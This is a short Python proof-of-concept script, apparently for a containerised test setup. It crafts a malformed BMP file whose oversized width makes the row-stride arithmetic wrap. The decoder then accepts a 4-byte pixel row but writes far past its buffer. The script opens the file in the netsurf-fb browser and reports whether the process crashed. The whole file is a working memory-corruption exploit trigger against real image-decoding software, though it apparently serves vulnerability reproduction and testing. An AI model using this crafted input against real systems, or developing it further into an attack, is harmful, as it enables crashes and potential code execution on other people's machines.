#!/usr/bin/env python3
# Run inside the container: python3 /opt/poc/exp/crash.py
#
# Minimal proof of the out-of-bounds write. The width makes 4 * width wrap to 4
# in the 32-bit row stride and in the per-row data check, so the 4-byte pixel
# row is accepted while the decoder writes one row of 0x40000001 dwords.

import struct
import subprocess
import sys

PATH = "/tmp/crash.bmp"
WIDTH = 0x40000001

size = 70 + 4
d = bytearray(size)
d[0:2] = b"BM"
struct.pack_into("<IHHI", d, 2, size, 0, 0, 70)
struct.pack_into("<IiiHHIIiiII", d, 14, 56, WIDTH, 1, 1, 32, 3, 4, 0, 0, 0, 0)
# Identity BITFIELDS masks make the pixel dword an unconditional 32-bit write.
struct.pack_into("<IIII", d, 54, 0xFF, 0xFF00, 0xFF0000, 0xFF000000)
d[70:74] = b"\xff" * 4
with open(PATH, "wb") as f:
    f.write(d)

r = subprocess.run(["netsurf-fb", "-f", "ram", "file://" + PATH],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
print("netsurf-fb exit=%d" % r.returncode)
sys.exit(0 if r.returncode != 0 else 1)
